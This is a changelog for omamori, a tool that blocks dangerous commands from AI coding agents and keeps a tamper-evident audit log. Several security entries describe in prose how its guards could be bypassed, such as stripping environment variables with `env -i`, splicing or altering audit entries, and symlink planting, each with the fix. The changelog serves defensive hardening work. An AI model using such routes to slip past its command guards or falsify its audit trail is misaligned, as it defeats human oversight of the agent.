([#177](https://github.com/yottayoshida/omamori/issues/177))
- **`omamori audit verify`'s success message now shows a version breakdown** — `N entries verified, chain intact. (X v1 + Y v2)` — whenever a log actually contains both `chain_version: 1` and `chain_version: 2` entries; a single-version log (before upgrading, or long after) gets no added parenthetical. ([#177](https://github.com/yottayoshida/omamori/issues/177))
- **New `invariants-check` CI invariant `chain-version-doc-sync`**: verifies SECURITY.md's `chain_version` schema-table row states the actual current `CHAIN_VERSION` constant from `src/audit/chain.rs`, so a future version bump that updates the constant but forgets the doc line is caught in CI instead of shipping silently stale (mirrors the existing `faq-doc-sync`/`contract-doc-sync` pattern). ([#177](https://github.com/yottayoshida/omamori/issues/177))
- **New ADR-0007** (`docs/adr/0007-no-in-place-rewrite-of-existing-audit-entries.md`): records, as an explicit decision rather than an implicit assumption, that existing `audit.jsonl` entries are never rewritten in place — including as part of a future `CHAIN_VERSION` migration. ([#177](https://github.com/yottayoshida/omamori/issues/177))

### Security

- **Hardened**: when the process's current working directory is unresolvable (e.g. deleted out from under a running command — an extremely rare condition), a *relative* `file_path` in an AI tool's hook payload is now blocked outright instead of being evaluated against the previous `/`-rooted fallback, which could under-match some `PROTECTED_FILE_PATTERNS` Subpath entries (e.g. `omamori/config.toml`) and allow through what should have been protected. This is the one behavior change carved out of the "no observable change" note above — it only affects the CWD-unresolvable edge case, never normal operation. ([#175](https://github.com/yottayoshida/omamori/issues/175))
- **Hardened**: a legacy-shaped audit entry (no `chain_version` at all) appearing *after* real chain entries have started now fails closed (`omamori audit verify` exit 1) instead of being silently counted as benign pre-#164 history. Legacy entries never participate in `prev_hash`/`seq` continuity tracking, so without this an attacker could splice unaudited content into the middle of an otherwise fully-verified chain by making it look legacy. Legacy entries at the head of the file — genuine history predating chain tracking — are unaffected; this only changes behavior for the shape no legitimate omamori installation produces (chain, then legacy, in that order). ([#177](https://github.com/yottayoshida/omamori/issues/177))
- **Hardened**: on `chain_version: 2` entries, a same-user attacker with direct `audit.jsonl` write access but without the HMAC secret can no longer alter `pid`/`ppid`/`parent_process`/`cwd_hash`/`wrapper_kind` without `omamori audit verify` detecting it (`broken_at`) — these 5 fields are now part of the HMAC-hashed `HashableEventV2`. This protection is **not retroactive**: `chain_version: 1` entries (every entry written before upgrading, permanently) remain exactly as unprotected for these fields as before — existing `audit.jsonl` bytes are never rewritten (ADR-0007). An attacker who has also read the secret remains able to forge a self-consistent chain regardless of `chain_version`, same as documented elsewhere in SECURITY.md's Defense Boundary. See `docs/adr/0006-process-provenance-excluded-from-entry-hash.md`'s 2026-07-26 update for the full before/after. ([#177](https://github.com/yottayoshida/omamori/issues/177))

## [0.15.2] - 2026-07-24

**Summary**: Internal cleanup release — closes out the CLI-flag-value-parsing helper migration (#392/#377/#451) across all 19 call sites, extends the `faq-doc-sync` CI invariant to catch numeric prose drift (#396/#397), and reduces redundant exe resolution in `doctor`/`status` (#446). No user-facing behavior change.

### Added

- **`faq-doc-sync` CI invariant now also verifies numeric claims in `docs/FAQ.md` prose** (break-glass duration default/range, concurrency cap, staging retention days/file cap) against their source constants in `src/break_glass.rs`/`src/config.rs`, closing a blind spot the invariant's own scope-note previously called out explicitly. A future constant change without a matching FAQ edit now fails CI instead of shipping silently stale. ([#396](https://github.com/yottayoshida/omamori/issues/396))

### Changed

- **Internal**: the `faq-doc-sync` invariant's anchor-existence and subcommand-existence checks now cache each source file's relevant content once instead of re-reading it per FAQ reference, matching the extract-once style already used by the `TRANSPARENT_WRAPPERS`/DI-13 invariants in the same script. No behavior change for well-formed input — verified byte-identical against the pre-refactor script output — with new loud-fail guards added only for the previously-untested case of a corrupted/unparseable extraction. ([#397](https://github.com/yottayoshida/omamori/issues/397))
- `docs/FAQ.md`'s explanation of `config disable` vs `override disable` is tightened; no change to the commands, error text, or their ordering. ([#398](https://github.com/yottayoshida/omamori/issues/398))
- **Internal**: `full_check()` now resolves the running omamori exe once and threads the result into `check_claude_hook_hash`/`check_codex_hook_hash`/`check_claude_settings_integration`/`check_cursor_snippet`, instead of each independently re-resolving it (up to 4 redundant resolutions per `omamori doctor`/`omamori status` run). Known trade-off: on a fresh/uninstalled setup running from a Homebrew Cellar path whose stable symlink is missing, this can now print one extra `omamori warning: Cellar path detected...` line that previously wasn't reached (since no check needed resolution yet) — accepted as a narrow edge case rather than adding a lazy/memoizing resolver. ([#446](https://github.com/yottayoshida/omamori/issues/446))
- **Internal**: extracted two shared CLI-flag-value-parsing helpers (`flag_value`/`flag_value_str` in `src/util.rs`) and migrated 13 hand-rolled "get the next arg or error" call sites across `install`/`setup`/`status`/`doctor`/`audit`/`report` to use them, removing 13 places where a copy-pasted `index += 2` could silently drift into an off-by-one. No observable behavior change — every error message, non-UTF8 value/flag-name handling, and adjacent-flag greedy value consumption is preserved and pinned by new characterization tests. `config_cmd.rs`'s 6 already-locally-deduplicated call sites were intentionally left for a follow-up issue, closed by #451 below. ([#392](https://github.com/yottayoshida/omamori/issues/392), [#377](https://github.com/yottayoshida/omamori/issues/377))
- **Internal**: `config_cmd.rs`'s `config add` parser now uses the same shared `flag_value_str` helper for its 6 flag-value call sites (`--command`/`--action`/`--match-any`/`--match-all`/`--destination`/`--message`), replacing a locally-duplicated `take_value` closure. No observable behavior change — every error message, non-UTF8 value folding, and adjacent-flag greedy value consumption is preserved and pinned by new characterization tests. The issue's accompanying proposal to relax the helpers' `FnOnce` bound to `Fn` was investigated and rejected: `Fn` is a *stricter* trait bound than `FnOnce` in Rust's trait hierarchy, so the change would have been a breaking tightening across all 19 call sites, not a relaxation, with no functional benefit (`err` is called at most once per call site). ([#451](https://github.com/yottayoshida/omamori/issues/451))

## [0.15.1] - 2026-07-23

**Summary**: Extends #327's hook version-drift detection to Codex CLI and Cursor, surfaces the product-contract version in `--version`, closes a relative-`audit.path` CWD-scatter hazard, and includes two previously-missing docs in the published crate.

### Added

- **`omamori --version` now appends the product-contract version**: e.g. `omamori 0.15.1 (Contract v1)`, sourced from a single `CONTRACT_VERSION` constant. The `contract-doc-sync` invariant (`scripts/check-invariants.sh`) now pins this constant against `docs/CONTRACT.md`'s header table (`| Contract version | vN |`) — a mismatch fails CI, so the tool's observable value cannot silently drift from the document that defines it. ([#422](https://github.com/yottayoshida/omamori/issues/422))
- **`omamori doctor` now checks `codex-pretooluse.sh` for hash and version drift** (#327 extended to Codex CLI): a new `codex-pretooluse.sh` `CheckItem` mirrors the existing `claude-pretooluse.sh` check exactly, including the `[version drift: ...]` advisory suffix when the installed wrapper's embedded `# omamori hook v{X}` comment disagrees with the running binary. This CheckItem WARNs whenever the wrapper is absent from omamori's own hooks directory, independent of whether Codex CLI (or `~/.codex`) is detected on the machine — `install --hooks` itself still only writes the wrapper when `~/.codex` exists, so a fresh install without it will now show a permanent Warn here rather than silently omitting the check. ([#381](https://github.com/yottayoshida/omamori/issues/381))
- **`omamori doctor`'s Cursor snippet check now detects version drift and exe-resolution failures the same way the Claude/Codex checks do** (#327 extended to Cursor): previously, when the currently-running omamori exe couldn't be resolved, the Cursor check silently reported `"(present, hash check skipped)"` with no version information — the exact masking scenario (e.g. a broken Homebrew Cellar symlink) #327 closed for Claude/Codex was still open for Cursor. A new `parse_cursor_snippet_version` extracts the version embedded in the snippet's JSON `_comment` field (`"Generated by omamori v{X}. Merge into .cursor/hooks.json"`), and the exe-resolution seam is now injectable (`ExeResolver`, matching the Claude/Codex pattern) so both the resolution-failure and hash-mismatch branches surface a `[version drift: ...]` suffix. The two dangling-exe-path branches deliberately keep their existing dangling-only message — a broken exe path is already the more actionable diagnosis there. ([#382](https://github.com/yottayoshida/omamori/issues/382))

### Changed

- **Version-drift advisory wording is now format-neutral**: `hook_version_drift_suffix`'s "no version comment"/"hook script's version comment is unparseable" messages (previously assuming a shell-comment source) now read "no version metadata found"/"version metadata is unparseable", since the same detection logic is now shared by Claude/Codex's shell-comment hooks and Cursor's JSON `_comment` field (#381/#382). No change to when the advisory appears, only its wording.

### Fixed

- **`AuditConfig::validate()` now neutralizes a relative `audit.path` override**: a relative `[audit] path = "audit.jsonl"` in a user- or AI-edited `config.toml` previously made every audit operation (`rotate_key`, `verify_chain`, `show_entries`, `AuditLogger::from_config`) resolve against the process CWD, reintroducing the exact #210-class CWD-scatter hazard (the HMAC secret and audit log written into whatever directory the command happened to run from — e.g. an AI agent's working git repo) that #371 closed for the `path = None` case, this time through the explicit-override path `resolved_audit_path()` never validated. `validate()` now drops a non-absolute `path` to `None` with a loud, actionable warning surfaced on every command via `emit_config_warnings` (now wired into all 5 `omamori audit *` subcommand entry points — `verify`/`show`/`unknown`/`key rotate`/`hash-cwd` — which had never called it, silently defeating this design's own visibility rationale for the exact commands issue #439 names), so `resolved_audit_path()` falls through to the HOME-derived default or fails closed when HOME is unusable — the same fail-close-with-recovery-hint pattern as #371/#373 and the `is_absolute()` filter `context::home_dir()` already applies to HOME and `config::validate_destination` applies to a rule's relative `destination`. `resolved_audit_path()` also gained a second, silent `is_absolute()` filter as defense-in-depth for any future caller constructing an `AuditConfig` without going through `validate()`. `omamori init`/`setup` never wrote a relative `audit.path`, so this was not exploitable through the shipped tooling — it hardens against hand- or AI-authored configs. If you were (accidentally) relying on a relative `audit.path` resolving against a particular CWD, that override is now ignored: audit logging falls back to the HOME-derived default (`$HOME/.local/share/omamori/audit.jsonl`), or is disabled if `HOME` is also unusable — set an absolute `audit.path` in config.toml to keep a custom location. `validate()` is the single choke point every audit entry point already routes through, so no call-site changes were needed beyond the warning wiring above. Absolute `audit.path` values, and `HOME` itself, remain trusted verbatim — this closes only the relative/empty-path case, not a deliberate absolute-path redirection or `HOME` manipulation (see SECURITY.md's Defense Boundary section). Discovered during PR #438 (#371) Phase 6-B adversarial review. ([#439](https://github.com/yottayoshida/omamori/issues/439))
- **`docs/CONTRACT.md` and `docs/FAQ.md` are now included in the published crate tarball**: both are linked from README, but neither was in `Cargo.toml`'s `include` list or `scripts/check-crate-contents.sh`'s allowlist, so a `cargo install omamori` user got a README pointing at files the package didn't contain. `docs/FAQ.md` had been missing since PR #399 (2026-07-13); `docs/CONTRACT.md` since its introduction in #401. Both are now added as exact allowlist entries (not a `docs/*.md` glob, to keep `docs/`'s non-shippable files — e.g. `.DS_Store`, `defense-boundary.json` — out of the crate). ([#424](https://github.com/yottayoshida/omamori/issues/424))
- **README's `omamori doctor` sample output was stale**: the `[Layer 2] Hook defense` count still read `4/4` after the `codex-pretooluse.sh` CheckItem was added, undercounting a healthy install's actual check total. Corrected to `5/5`, confirmed against a real `omamori doctor` run in an isolated sandbox.

## [0.15.0] - 2026-07-22

**Summary**: Batch E cleanup (3 internal-refactor closures), unifies the last two divergent HOME resolvers onto one fail-close source (#373, breaking), removes `rotate_key`'s CWD-fallback bandaid (#371, breaking), and reconciles Codex CLI Tier claims across SECURITY.md/RELEASE.md/README with `docs/CONTRACT.md`'s Tier 1/2 model (#423).

### Changed

- **`break_glass_cmd.rs`**: `create_activation_event`/`create_deactivation_event` now build their `AuditEvent` through the shared `build_break_glass_event` helper instead of hand-writing all 15 fields, closing the duplication `create_expired_observed_event` and `create_denied_activation_event` already avoided. Two new characterization tests (`activation_event_preserves_human_provenance_and_shape`, `deactivation_event_preserves_human_provenance_and_shape`) pin the exact field values per call site — the only regression net against an accidental `provider`/`action` argument swap, since neither function previously had unit or CLI-level test coverage and the HMAC audit chain cannot detect a semantically-wrong-but-well-formed field. ([#375](https://github.com/yottayoshida/omamori/issues/375))
- **`installer.rs`/`engine/shim.rs`**: unified 2 of 3 divergent exe-injection DI-seam shapes onto `Option<&Path>`. `regenerate_hooks_for_exe` previously took a mandatory `stable_exe: &Path`; it now takes `exe_override: Option<&Path>` matching `ensure_hooks_current_at_with_verifier_and_exe`'s existing shape, with the `None`-branch resolution logic (`resolved_current_omamori_exe()`, fail-closed on error) folded in and `regenerate_hooks_with_verifier` reduced to a one-line wrapper. A new regression test (`hooks_current_rejects_dev_build_path_injected_via_exe_override`) closes a negative-control gap flagged during review: the shim-side seam previously had no direct test proving a dev-build path injected via `exe_override` gets rejected rather than silently bypassing the #354 guard. `docs/adr/0004-hook-exec-path-provenance-policy.md` promoted to Accepted and updated to document the third seam (`auto_setup_codex_if_needed_with_exe`, already `Option<&Path>`-shaped) and its intentionally different resolution behavior. ([#376](https://github.com/yottayoshida/omamori/issues/376))
- **`omamori setup --dry-run`**: now previews the #354 implicit-dev-build-path rejection instead of silently reporting "would install hooks" for a run that would actually be rejected. A dry run from a dev checkout with no `--source` shows a `WARNING` on the `[1/3]` Hooks line, an advisory that the remaining steps won't be reached, and `(not reached)` labels on the `[2/3]`/`[3/3]` section headings — added during `/simplify` review after an earlier draft's advisory-line-only approach left the preview self-contradictory (announcing steps wouldn't be reached, then detailing them anyway). `--source` still bypasses the gate with no warning, matching `install()`'s own bypass; `current_exe()` resolution failure falls back to the unwarned preview rather than changing dry-run's exit code. The preview and `install()`'s actual enforcement now share one predicate (`would_reject_implicit_dev_build`) and one path-resolution step (`resolve_source_target`), closing a known, previously-accepted gap documented in ADR-0004. ([#380](https://github.com/yottayoshida/omamori/issues/380))
- **BREAKING: `installer::default_base_dir()` now returns `Option<PathBuf>`** (was `PathBuf`, fail-open to `.` when `HOME` was unset/empty/relative). This closes the last of three independently-diverging HOME resolvers flagged in #373: `context::home_dir()` (strictest — `None` on unset/empty/relative, unchanged), the now-deleted `installer::home_dir()`, and `default_base_dir()` itself all now route through the single fail-close `context::home_dir()`. Call sites split into three classes: `install`/`uninstall`/`status`/`doctor`/`setup` (Class A) now return a loud, actionable `AppError::Config` — `cannot resolve a base directory — HOME is unset, empty, or relative (must be absolute)` plus a `--base-dir`/`HOME` recovery hint — instead of silently writing `./.omamori` into whatever directory the command happened to run from (the #210 CWD-pollution failure mode this PR closes); `config init`/`config add`/`config disable`/`config enable` (Class B) already succeed on `XDG_CONFIG_HOME` alone and now just silently skip their best-effort integrity-baseline refresh when `HOME` is unusable, rather than erroring a config write that already landed; and the PATH-shim hot path (`run_shim`, Class C) skips only self-repair housekeeping (hook/settings regen, integrity canary, the audit-throttle sentinel) — the actual protection decision (`run_command`) runs unconditionally regardless of `HOME`, pinned by new regression tests (`run_shim_still_blocks_dangerous_command_when_home_unset`, `run_shim_skips_housekeeping_without_cwd_writes_when_home_unset`). A related, independently-discovered gap in `context.rs`'s `~/`-tilde expansion (it read `HOME` directly rather than through the fail-close resolver, so `HOME=""` silently reinterpreted `~/foo` as the relative path `foo`) is fixed in the same PR — an unusable `HOME` now leaves the literal `~/foo` string untouched instead of guessing. `audit_warn_sentinel_path` (#372) is folded into this unification — it now delegates to `default_base_dir()` instead of duplicating its own path logic, closing #372 as a side effect. 0.x version, so this ships as a minor bump per existing policy. ([#373](https://github.com/yottayoshida/omamori/issues/373), [#372](https://github.com/yottayoshida/omamori/issues/372))
- **BREAKING: `audit::rotate_key()` now takes `path: &Path` instead of `config: &AuditConfig`** — the last audit-subsystem function still resolving its own path internally, and the only one still fail-open (its removed `secret::default_audit_path()` helper fell back to a CWD-relative path when `HOME` was unset/empty/relative — the same #210-class bug #373 closed elsewhere). Callers now resolve through `resolved_audit_path()` (the fail-close resolver `verify.rs`/`report.rs`/`provenance.rs`/`doctor.rs` already use) before calling `rotate_key`, exactly as issue #371 specified. This also removes `audit_cmd.rs`'s `rotate_key_would_use_cwd_fallback` — a caller-side predicate that re-implemented `rotate_key`'s internal HOME-resolution logic from outside just to guess whether it would hit the CWD fallback, which could silently drift from the logic it was mirroring. `rotate_key`'s own fail-close boundary is now enforced by the type system instead of a duplicated runtime guess. User-visible behavior (when `omamori audit key rotate` errors, and its exact message) is unchanged — verified to be byte-identical across the HOME unset/empty/relative/absolute boundary. A new integration test (`tests/cli.rs`) proves the wiring end-to-end: with `HOME` unset, `rotate` exits non-zero and creates no `audit-secret`/`audit-secret.*.retired` file in the CWD. ([#371](https://github.com/yottayoshida/omamori/issues/371))
- **docs**: reconciled SECURITY.md's Defense Boundary Matrix status legend, RELEASE.md's v1.0 release gate, `docs/defense-boundary.json`'s `status_vocabulary`/`layer2_note`, and README's Tool Compatibility table with `docs/CONTRACT.md`'s Tier 1/Tier 2 model (#401) — all four previously described Codex CLI (and, in README's table, Cursor) with more verification confidence than Tier 2 ("expected to work, not contractually guaranteed, no continuous acceptance verification") actually grants: SECURITY.md's legend and README's table used the same "tested"/"supported" wording as for Claude Code with no tier qualifier, and RELEASE.md gated Codex CLI on the identical live-path acceptance criterion as Claude Code. Codex CLI stays Tier 2 going forward — this is a documentation-only wording fix, not a scope or CI change. Closes CONTRACT.md's previously-disclosed "Known inconsistency" note. ([#423](https://github.com/yottayoshida/omamori/issues/423))

## [0.14.1] - 2026-07-21

**Summary**: Publishes a machine-readable, CI-enforced projection of SECURITY.md's Defense Boundary Matrix for external tooling and dashboards (#405).

### Added

- **`docs/defense-boundary.json`** and **`docs/defense-boundary.schema.json`**: a machine-readable strict projection of SECURITY.md's Defense Boundary Matrix (24 rows across the Caught / Not caught — by design / Not caught — structural limit tables), for external tooling and dashboards. Status values are split into a base token and a free-text note (e.g. `supported (v0.10.1)` → `layer1: "supported"`, `layer1_note: "v0.10.1"`); prose columns (Reason/Why/Mitigation/Verified by) are carried verbatim but not machine-verified against SECURITY.md. `scripts/check-boundary-matrix.sh` (new `invariants-check` CI steps) enforces both directions of drift: row-count parity per table, Surface-cell set equality, Caught-table status base-token equality, legend-vocabulary sync, and `matrix_version` sync with the SECURITY.md heading — all derived from the markdown each run, never hardcoded. `--self-test` mode injects one violation per check into a temp copy and asserts the exact resulting FAIL label — 16 passes, mirroring `verify-claims.sh`'s inverted-control pattern. SECURITY.md's legend gained the `not covered` / `not applicable` terms it was already using in cells but never defined, and the Known-bypass-becomes-row rule gained a 4th step pointing at this file. ([#405](https://github.com/yottayoshida/omamori/issues/405))

## [0.14.0] - 2026-07-17

**Summary**: Freezes omamori's 1.0 product contract in `docs/CONTRACT.md` (#401), plus an unrelated CI fix (#426) for a pre-existing clippy failure on `main`. Adds a disclosure timeline and redaction policy to SECURITY.md, a sandbox/omamori reference architecture, and a 30-day external evaluation kit (#404, #407, #408). Machine-verifies README's Verifiable Claims table against CI job ids, CONTRACT.md guarantee IDs, and named test citations, closing Epic #409's last open item (#403).

### Added

- **`docs/CONTRACT.md`**: the frozen 1.0 product contract consolidating omamori's guarantee statements — previously scattered across README and SECURITY.md — into one document. Six guarantees (`G-1`..`G-6`), each with a `Verify` command and a `Boundary` link into SECURITY.md; non-guarantees at the category level (links only, no bypass-payload enumeration); a Tier 1 (Claude Code, contractually pinned) / Tier 2 (Codex CLI + Cursor, expected-to-work but not contractually pinned) tool structure; a breaking-change policy across 3 surfaces (rule-matching behavior, CLI, audit-chain verification — `config.toml` schema explicitly excluded); and an explicit 1.0 out-of-scope list (Windows, LLM-based classification, hierarchical policy packs, exhaustive multi-tool support). The contract freezes semantics only — no schema values, API signatures, or `CHAIN_VERSION` numbers — so the already-planned breaking changes in [#177](https://github.com/yottayoshida/omamori/issues/177) and [#175](https://github.com/yottayoshida/omamori/issues/175) won't require rewording it. README now links to it, with a short note clarifying that the Tool Compatibility table's `Supported` status describes active integration, not a contractual commitment. A known, disclosed inconsistency: SECURITY.md's status legend, RELEASE.md's v1.0 gate, and README's Tool Compatibility table all currently describe Codex CLI with more confidence than Tier 2 implies — tracked in [#423](https://github.com/yottayoshida/omamori/issues/423), not silently left as a gap. ([#401](https://github.com/yottayoshida/omamori/issues/401))
- **`contract-doc-sync` invariant** in `scripts/check-invariants.sh` (mirrored from the existing `faq-doc-sync` invariant): keeps `docs/CONTRACT.md` from rotting by resolving SECURITY.md anchors, CONTRACT.md's own same-document anchors, `omamori` CLI subcommand references, README→CONTRACT.md link existence, forbidden over-claim language, and guarantee-ID uniqueness plus sequence completeness (catches both a mid-sequence guarantee being silently dropped and the trailing/highest-numbered one being deleted, without capping how many guarantees can legitimately be added later).
- **SECURITY.md Disclosure timeline and Redaction policy**: a 90-day embargo upper bound for confirmed in-scope bypasses, framed as the reporter's right to disclose (not a maintainer fix commitment) and immune to being reset by an interim maintainer acknowledgment. Documenting a bypass as a structural limit is a valid resolution in its own right, not a stall. Redaction policy: no discretionary tier — once resolved, a bypass follows the existing Known-bypass-becomes-row rule in full — with one narrow carve-out for bypasses chaining through an unfixed third-party vulnerability (the third-party detail is held until fixed or the embargo lapses; omamori's own mitigation and the existence of the gap are still disclosed on the normal timeline, and using the carve-out requires a known-limit entry recording it). A new Corpus PR review criterion gives reviewers a citable basis to reject exploit walkthroughs in public PR descriptions or commit messages. ([#404](https://github.com/yottayoshida/omamori/issues/404))
- **`docs/reference-architecture.md`**: a responsibility-boundary table between omamori's semantic layer and provider sandboxes' OS boundary, with concrete examples of what each layer catches that the other structurally cannot; a bidirectional anti-claim (neither layer substitutes for the other); and per-tool setup notes for Claude Code, Codex CLI, and Cursor, cross-referencing each tool's CONTRACT.md Tier 1/2 status so the notes don't imply a contractual commitment the tier doesn't back. Linked from README's Sandbox complementarity section and CONTRACT.md's Authority Map. ([#407](https://github.com/yottayoshida/omamori/issues/407))
- **`docs/evaluation-kit.md`** and a GitHub issue form (`.github/ISSUE_TEMPLATE/evaluation-feedback.yml`): a self-contained 30-day checklist for external evaluators, reporting only aggregate `omamori report`/`doctor` output — no raw command history. The form has no public field for reporting a missed accident; that routes to SECURITY.md's private vulnerability reporting instead, to avoid disclosing an unfixed gap in a public issue. An early-stop report (disable/uninstall + why) is treated as a complete, valid submission on its own — arguably the most useful signal the kit can capture. ([#408](https://github.com/yottayoshida/omamori/issues/408))
- **`extdocs-doc-sync` invariant** in `scripts/check-invariants.sh` (mirrored from `contract-doc-sync`, scoped to the two new docs above): resolves SECURITY.md/CONTRACT.md/README.md anchor references, each doc's own same-document anchors, `omamori` CLI subcommand references (from both fenced ```bash blocks and backtick prose), README backlink existence, and forbidden over-claim language. Each of the two target docs is checked independently — a missing file does not suppress checks on the other.
- **`scripts/verify-claims.sh`** (new `claims-check` CI job): README's Verifiable Claims table maps 5 rows to CI job ids, CONTRACT.md guarantee IDs, and a "Verify yourself" command per row — this script keeps that mapping from silently rotting rather than re-proving each claim's behavior (that's already covered by named cargo tests). Five checks: the table↔CI-job-id↔G-ID↔"Verify yourself"-text mapping stays in sync, with no `continue-on-error: true` escape hatch on a mapped job (M1); a Cargo.lock dependency allowlist and a hook-decision-path source-token scan close claim 4's one true gap — "no network dependency, no model call" had zero existing machine enforcement (M2/M3); the honest-limitation prose for claims 2/3/4 hasn't been silently deleted (M4); and the 13 named cargo tests backing claims 1/2/3/5 still exist and aren't `#[ignore]`d (M5). `--self-test` mode injects one violation per check into a temp copy (never the product's own files) and asserts the exact resulting FAIL — 7 passes, run every CI invocation, mirroring `test-isolation-canary-self-test`'s inverted-control pattern. Claim 5's "Verify yourself" cell now runs `CLAUDECODE=1 omamori config disable rm-recursive-to-trash`, which actually exercises the AI-environment-gated block the claim describes (the previous `omamori --help` proved nothing); `docs/CONTRACT.md`'s G-5 Verify block and G-3 Verify block (which was missing `omamori status`) were brought into sync with README as part of this work. New test `hook_deny_blockstructural_creates_audit_entry` (`tests/hook_integration.rs`) closes claim 2's one gap with no existing direct assertion — the `BlockStructural` `HookCheckResult` variant's audit-chain write was implemented but untested until now. ([#403](https://github.com/yottayoshida/omamori/issues/403))

### Fixed

- **CI: `Clippy (ubuntu-latest)` failing on every `main` run since #421 merged** — unrelated to that PR's own diff. The CI Ubuntu runner's stable Rust toolchain resolved to 1.97.0, which flags the pre-existing `wrapper_kind: _, ..` destructuring pattern in `src/cli/explain.rs` and `src/engine/hook.rs` under `clippy::unneeded_wildcard_pattern` (`..` alone already matches any remaining fields). Removed the redundant `wrapper_kind: _,` from both match arms — no behavior change. ([#426](https://github.com/yottayoshida/omamori/pull/426))

## [0.13.1] - 2026-07-16

**Summary**: Process provenance on Layer 1 audit events for post-incident correlation (#420), plus four changes already merged to main since v0.13.0's tag that this release now ships: a Phase 2 backstop rule closing an `env -i` bypass of `audit key rotate` (#387), symlink-planting hardening for `move_to_dir`'s staging subdirectory (#410), audit-chain recording of `config disable`/`enable`/`add` mutations (#394), and GitHub Private Vulnerability Reporting setup (#402).

### Added

- **Layer 1 (PATH shim) audit events carry process provenance** — `pid`, `ppid`, `parent_process` (the launching process's resolved exec path via `proc_pidpath`, never `argv[0]`), and `cwd_hash` (a domain-separated HMAC of the working directory at collection time, distinct from `target_hash`). Collection is fail-open: any failure degrades the affected field to `None` and never blocks the guarded command or the audit append. This was added after a real incident where a repeating destructive command pair fired 16 times in one day and could not be traced back to its launching process using `target_hash` alone. Provenance is forensic best-effort, not an authenticated identity — a shell hop, deliberate orphaning, a double-fork, or a crafted binary name can each launder or defeat it (documented as a limitation, not a guarantee). Layer 2 (hooks) is deliberately out of scope — the motivating incident had zero Layer 2 events. ([#420](https://github.com/yottayoshida/omamori/issues/420))
- **`omamori audit hash-cwd <path>`**: hashes a candidate directory against every HMAC key in the keyring (active plus any retired from a prior rotation) and both the raw and symlink-resolved forms of the path, so an investigator can grep the audit log for a match without knowing which key was active or whether the logged value used the resolved path.
- **`docs/adr/0006-process-provenance-excluded-from-entry-hash.md`**: records the decision to keep the four new provenance fields outside `HashableEvent` (`CHAIN_VERSION` stays at `1`) — they are advisory, not tamper-evident, with the tamper-evidence upgrade tracked under issue #177's future `CHAIN_VERSION` 1→2 migration. Existing audit chains remain verifiable unchanged; `GOLDEN_ENTRY_HASHES` and the `HashableEvent` field-order golden test (GR-002) are unaffected.
- **`config disable`/`config enable`/`config add` now append an audit event on success** — `action` gets new string values (`config-disable`/`config-enable`/`config-add`), `detection_layer` is `config-mutation`, `provider` is `cli`. Only the rule name and command verb are recorded, never a rule's content (destination, match patterns, message), consistent with the existing `target_hash` HMAC-hashing-of-paths privacy design. `override disable`/`override enable` are not yet covered — disclosed as a follow-up in SECURITY.md. ([#394](https://github.com/yottayoshida/omamori/issues/394))
- **GitHub Private Vulnerability Reporting is now enabled**, with the intake path documented in SECURITY.md (channel, response-time expectation, in-scope/out-of-scope criteria) and cross-referenced from README. ([#402](https://github.com/yottayoshida/omamori/issues/402))

### Fixed

- **`omamori audit key rotate` is now covered by a Phase 2 backstop rule** (`omamori-audit-key-rotate-block`), closing a gap where `env -i` could strip detector env vars and bypass the runtime `guard_ai_config_modification` check that was previously the only protection. Mirrors the 7 existing `omamori-*-block` self-protection rules and is registered as non-bypassable via break-glass. Core rule count is now 15 (was 14). ([#387](https://github.com/yottayoshida/omamori/issues/387))
- **`move_to_dir`'s timestamped staging subdirectory is hardened against symlink planting** — it previously used non-exclusive `create_dir_all` with no symlink check, so a symlink pre-planted at the predictable `<destination>/<unix-secs>` path could redirect the quarantine `rename` to an attacker-controlled location. Now uses exclusive `create_dir` with a high-entropy random suffix (`{timestamp}-{16-hex}`), retrying with a fresh random suffix (never a predictable sequential one) up to 8 times before failing closed with zero files moved. A same-user active-watcher race between the exclusive create and the subsequent renames remains a documented residual risk (SECURITY.md), deferred to future fd-relative hardening. ([#410](https://github.com/yottayoshida/omamori/issues/410))

## [0.13.0] - 2026-07-15

**Summary**: `InstallOptions` provenance-carrying newtype (#378, breaking) plus automated coverage for `auto_setup_codex_if_needed`'s previously-untested ACCEPT path (#379, no behavior change).

### Changed

- **BREAKING**: `installer::InstallOptions`'s `source_exe: PathBuf` and `source_is_explicit: bool` fields are replaced by a single `source: SourceExe` field — an enum (`SourceExe::Implicit(PathBuf)` / `SourceExe::Explicit(PathBuf)`) that carries a source path together with its provenance, instead of relying on callers to keep two separate fields in sync. `InstallOptions` is part of `omamori`'s public API (`pub mod installer`); downstream struct-literal construction of `InstallOptions` must be updated to set `source` instead of `source_exe`/`source_is_explicit`. Behavior is unchanged — the #354 dev-build provenance gate's logic is preserved verbatim. ([#378](https://github.com/yottayoshida/omamori/issues/378))

## [0.12.6] - 2026-07-14

**Summary**: config-validation bug batch (#391, #389, #388). Fixes destination validation silently passing nonexistent paths under a blocked system prefix, `config disable`/`config add` diverging on non-`[[rules]]` TOML shapes, and `config disable`/`config enable` never accepting custom (non-built-in) rule names.

### Fixed

- **`validate_destination`'s blocked-prefix check no longer silently passes a nonexistent path under a blocked system prefix** (e.g. `/etc/made-up-name`) — it previously required `Path::canonicalize()` to succeed on the whole path, which requires the whole path to already exist. It now walks up to the nearest existing ancestor, canonicalizes that (resolving any symlink in the ancestor chain), rejoins the missing tail, and lexically folds the result before a segment-aware `Path::starts_with` comparison — which also fixes 7 false positives the previous `str::starts_with` comparison produced (`/usr-local`, `/etcetera`, `/vartmp`, `/binary`, `/private-data`, `/Systemx`, `/sbinx`). Runtime `move_to_dir` is unaffected — it remains the fail-close authority and shares only the resolved-path/blocked-prefix comparison, not the validate-time leniency. ([#391](https://github.com/yottayoshida/omamori/issues/391))
- **`config disable`/`config add` no longer diverge on config.toml shapes other than `[[rules]]` array-of-tables** (a bare `[rules]` table, a scalar `rules` value, or an inline array `rules = [{...}]`) — `disable`'s previous fallback silently overwrote whatever was there via `doc.insert`, while `add` correctly refused. Both (and `config enable`) now share a single `get_or_create_rules_array` helper that always refuses non-destructively on these shapes, leaving config.toml byte-for-byte unchanged. ([#389](https://github.com/yottayoshida/omamori/issues/389))
- **`config disable`/`config enable` now accept custom (non-built-in) rule names**, not just the 14 built-in rule ids — a rule created via `config add` can finally be toggled without hand-editing `config.toml`. `override disable`/`override enable` are unaffected and remain core-only. A custom rule's disable is an in-place `enabled = false` rewrite of its existing entry (never a stub push, which would risk a first-name-wins data-loss trap against a duplicate raw entry). ([#388](https://github.com/yottayoshida/omamori/issues/388))
